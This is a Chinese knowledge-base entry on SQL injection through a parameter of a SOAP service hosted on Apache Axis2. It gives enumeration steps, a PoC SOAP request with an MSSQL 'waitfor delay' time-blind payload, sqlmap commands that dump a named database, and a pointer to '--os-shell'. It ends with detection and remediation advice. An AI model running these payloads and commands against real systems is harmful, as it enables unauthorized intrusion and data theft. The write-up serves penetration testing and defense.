---
id: web-generic-sqli-axis2-soap-service-param-sqlmap
title: Axis2 业务 SOAP 服务参数 SQL 注入：services/<服务>.<服务>HttpSoap11Endpoint 的 urn 参数加标记交 sqlmap 时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: axis2-soap-service-param-sqli-sqlmap
tags:
- sqli
- soap
- axis2
- java
- webservice
- sqlmap
- mssql
- time-blind
- stacked-queries
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1277
  verified_at: '2026-12-14T23:22:32+08:00'
  notes: 已对照原文与 12 张图片核对：MyService.isShow 的 method 参数 SQL 注入经 Acunetix 报出、sqlmap 确认 stacked queries/MSSQL 2012 并取到 chd_lv 库；原文未标注受影响版本（业务服务注入，非 Axis2 组件漏洞），已 clear；PoC 命名空间按原文 WSDL 改为 http://service
url: /docs/web/generic/sqli/web-generic-sqli-axis2-soap-service-param-sqlmap/
draft: false
kb_aliases:
- Axis2 SQL 注入
- axis2/services 注入
- HttpSoap11Endpoint 注入
- SOAPAction urn 参数注入
- Axis2 WebService 参数注入
- urn:method 注入
---

## 一句话结论

Axis2 只是 SOAP 传输与分发层，业务服务把 operation 参数（如 `<urn:method>`）拼进 SQL 时与普通参数一样可注入；从 `/axis2/services/listServices` 与 `?wsdl` 枚举出服务、operation、参数后，抓取 `services/<服务>.<服务>HttpSoap11Endpoint/` 的 SOAP 请求，在参数值处放 sqlmap 标记 `*` 用 `-r` 跑，即可确认注入并拖库（文中后端为 MSSQL 2012，堆叠/时间盲注成立）。

## 原理

- **攻击面由 Axis2 自己暴露**：Axis2 的 Services 页面（`/axis2/services/listServices`）列出全部已部署服务及其 operation；每个服务可访问 `?wsdl` 拿到 targetNamespace、operation 名、参数名与类型。Axis2 为每个服务生成 `HttpSoap11Endpoint`/`HttpSoap12Endpoint` 等端点，SOAP 请求的 `SOAPAction` 形如 `"urn:<operation>"`，参数放在 `<urn:<operation>><urn:<参数名>>值</urn:<参数名>></urn:<operation>>` 的元素文本里。
- **SOAP 外壳不提供任何注入免疫**：Axis2 负责解析 XML 信封并把元素文本交给业务方法，业务方法再交给 DAO。只要 DAO 把该字符串拼进 SQL 文本（而非参数化绑定），注入即成立；XML 结构只要求 payload 不破坏信封语法，单引号、分号、注释符都能放进元素文本。
- **引号可用 XML 实体表达**：元素文本中的 `'` 写成 `&apos;` 同样合法，服务端 XML 解析后还原为 `'`，因此 payload 如 `&apos;; waitfor delay &apos;0:0:5&apos;--` 不会破坏信封，却会以单引号形式进入 SQL。
- **sqlmap 标记只替换参数值**：把完整请求保存为文件，在注入参数值内加 `*`（custom injection marker），sqlmap 识别后只在标记位置替换 payload，信封其余部分保持原样；文中 sqlmap 从保存的请求恢复会话，判定类型为 stacked queries，后端 DBMS 为 Microsoft SQL Server 2012，`WAITFOR DELAY` 时间盲注生效并取到当前库名。
- **为什么扫描器能直接报**：AWVS/Acunetix 对 `?wsdl` 做扫描时会解析服务描述并自动对 SOAP 端点发探测请求，文中即由扫描器报出 Blind SQL Injection 并给出带 `waitfor delay` 的样例请求，再用 sqlmap 复跑确认。

## 触发条件

- 目标部署 Apache Axis2，`/axis2/` 可达且 `/axis2/services/*` 暴露业务服务（非仅 Version 等内置服务）。
- 某个 operation 的参数被业务代码拼接进 SQL 文本（需逐个 operation 测试；文中 WSDL 可见 selectLineInfo 的 lineCode/userName/password、main 的 args 等参数，实际确认的注入点是 isShow 的 method 参数）。
- 后端为 MSSQL（文中 2012，`waitfor delay` 可用）；其他数据库换对应盲注语法（`sleep`、`pg_sleep`、`dbms_pipe.receive_message`）。
- 攻击机可访问 SOAP 端点，能重放完整 SOAP 请求。

## 利用步骤

1. 访问 `/axis2/` 确认 Axis2；进入 Services 或直接访问 `/axis2/services/listServices`，记录服务名与 operation 列表（如 MyService 的 getLineFirstLast、selectLineInfo、main 等）。
2. 访问 `/axis2/services/<服务>?wsdl`，从 WSDL 取 operation、参数名/类型、命名空间；构造 `POST /axis2/services/<服务>.<服务>HttpSoap11Endpoint/`，`SOAPAction: "urn:<operation>"`。
3. 正常调用一次记录响应；用 AWVS/Acunetix 扫 `?wsdl` 或 Burp 抓包，在疑似参数处手工加 `'`、`&apos;; waitfor delay &apos;0:0:5&apos;--` 观察 SQL 报错/固定延迟。
4. 把完整请求保存为文件（如 test.txt），在注入参数值末尾加 sqlmap 标记 `*`（保持 XML 合法）。
5. `sqlmap -r test.txt`（或 `--data` 携带带标记的 body）确认注入点、类型与 DBMS；随后 `--dbs`、`-D <库> --tables --dump` 拖库。
6. 需要进一步时用 `--is-dba` 看权限；MSSQL 账号为 sysadmin 且 xp_cmdshell 开启时可继续 `--os-shell`（原文未演示，属延伸）。

## PoC

```http
POST /axis2/services/MyService.MyServiceHttpSoap11Endpoint/ HTTP/1.1
Host: <target>
Content-Type: text/xml
SOAPAction: "urn:isShow"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:urn="http://service">
  <soapenv:Body>
    <urn:isShow>
      <urn:method>abc&apos;; waitfor delay &apos;0:0:5&apos;--*</urn:method>
    </urn:isShow>
  </soapenv:Body>
</soapenv:Envelope>
```

说明：`urn` 前缀的命名空间以目标 WSDL/实际抓到的请求为准；`*` 为 sqlmap 标记，实际发送时由 sqlmap 替换；手工验证时去掉 `*`，对比带/不带 `waitfor` 的响应耗时（约 5 秒即注入成立）。文中 sqlmap 日志：`Parameter: SOAP #1* (custom POST)`、`Type: stacked queries`、`back-end DBMS: Microsoft SQL Server 2012`、`current database: 'chd_lv'`；跑注过程中目标多次返回 500，属探测载荷被拒，不影响已确认的注入点。

```bash
sqlmap -r test.txt
sqlmap -r test.txt --dbs
sqlmap -r test.txt -D chd_lv --tables --dump
```

## 变体与关联

- **端点变体**：同一服务还有 `HttpSoap12Endpoint`、`HttpEndpoint` 等，SOAPAction/Content-Type 按实际绑定调整；WSDL 中每个 operation 都可作为候选注入点。
- **参数变体**：字符串、数字、`in (...)` 等上下文按报错/延迟选择闭合；同一服务的其他 operation 往往共用 DAO 拼接模式，应逐一测试。
- **发现手段**：AWVS/Acunetix 扫 `?wsdl` 可自动报 Blind SQL Injection 并给样例 payload；Burp 抓包后交 sqlmap 更可控。文中先由扫描器定位，再保存请求交 sqlmap 复跑。
- **关联**：[[web-generic-sqli-asmx-soap-param-sqlmap-os-shell]]（asmx SOAP 参数注入 + sqlmap 的同型工作流）、[[web-java-framework-xfire-soap-parameter-sql-injection]]（Java SOAP 参数直落 SQL 文本、预编译失效原理）。
- **边界**：参数化查询/强类型转换、WSDL 关闭但方法仍可盲调（需自行构造信封）、数据库账号低权限或 `waitfor` 被 WAF 拦截时，利用受限。

## 检测与防御

- **修复**：业务代码统一使用参数化查询/绑定变量，禁止把 SOAP 参数拼进 SQL 文本；动态表名/排序用白名单。
- **收缩面**：不需要时关闭 WSDL 与未使用的服务/operation，对 `/axis2/services/*` 统一鉴权并限制来源；生产环境不发布调试/高危 operation。
- **最小权限**：应用数据库账号非 sysadmin，禁用堆叠查询与 xp_cmdshell；数据库限制出站。
- **检测**：SOAP 请求体出现 `waitfor`、`&apos;`、`--`、`;`、`sleep(` 等特征；同一端点短时间高频不同参数、响应时间出现固定数秒延迟、500 错误率异常升高；数据库日志出现带 `WAITFOR DELAY` 的查询。
